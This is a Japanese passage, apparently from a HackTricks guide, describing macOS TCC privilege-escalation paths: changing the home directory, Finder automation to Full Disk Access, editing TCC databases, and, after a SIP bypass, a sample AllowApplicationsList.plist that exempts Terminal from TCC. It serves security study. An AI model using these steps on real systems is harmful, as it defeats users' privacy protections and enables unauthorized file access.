**`kTCCServiceSystemPolicySysAdminFiles`** を使うと、ユーザーのホームフォルダーを変更する **`NFSHomeDirectory`** 属性を **変更** でき、その結果 **TCC をバイパス** できます。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>ユーザー TCC DB から FDA へ

**ユーザー TCC** データベースへの **書き込み権限** を得ても、自分自身に **`FDA`** 権限を付与することは **できません**。それを付与できるのは、システムデータベースにあるものだけです。

しかし、自分自身に **`Automation rights to Finder`** を付与することは **できます**。そして、前述の手法を悪用して FDA\* へ権限昇格できます。

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA から TCC 権限へ**

**Full Disk Access** の TCC での名前は **`kTCCServiceSystemPolicyAllFiles`** です。

これが本当の権限昇格だとは思いませんが、役立つかもしれないので記載します。FDA を持つプログラムを制御できるなら、**ユーザーの TCC データベースを変更し、自分自身に任意のアクセス権を付与できます**。FDA 権限を失う可能性がある場合、これは永続化の手法として役立ちます。

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**SIP バイパスから TCC バイパスへ**

システムの **TCC データベース** は **SIP** によって保護されています。そのため、**指定された entitlement を持つプロセスだけが変更できます**。したがって、攻撃者が **ファイル** に対する **SIP バイパス**（SIP によって制限されたファイルを変更できること）を発見した場合、次のことが可能になります。

- TCC データベースの **保護を解除** し、自分自身にすべての TCC 権限を付与する。たとえば、次のいずれかのファイルを悪用できます。
  - システムの TCC データベース
  - REG.db
  - MDMOverrides.plist

ただし、この **SIP バイパスを悪用して TCC をバイパスする** 別の方法もあります。ファイル `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` は、TCC の例外を必要とするアプリケーションの許可リストです。したがって、攻撃者がこのファイルの **SIP 保護を解除** し、自分の **アプリケーション** を追加できれば、そのアプリケーションは TCC をバイパスできます。\
たとえば、terminal を追加するには次のようにします。

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>TCC のバイパス


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [macOS TCC.db の詳細な分析 - Rainforest QA ブログ](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - com.apple.macl を追跡するスクリプト（brunerd による Gist）](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [com.apple.macl の追跡と対処](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [偶然と意図的な手法による macOS TCC のユーザープライバシー保護のバイパス](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [ホームディレクトリを変更して TCC をバイパスする、別名 CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [TCC における SQL インジェクション：そして、なぜそれが（おそらく）セキュリティリスクではなかったのか（今回は）](https://wts.dev/posts/tcc-sql-injection/)
- [7] [macOS における TCC.db の場所と取得](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [macOS App Sandbox の設定](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [カメラのエンタイトルメント](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Apple デバイス向けプライバシー設定ポリシー制御のデバイス管理ペイロード設定](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [誘導から侵害に至るまでの macOS への侵入を分析する](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
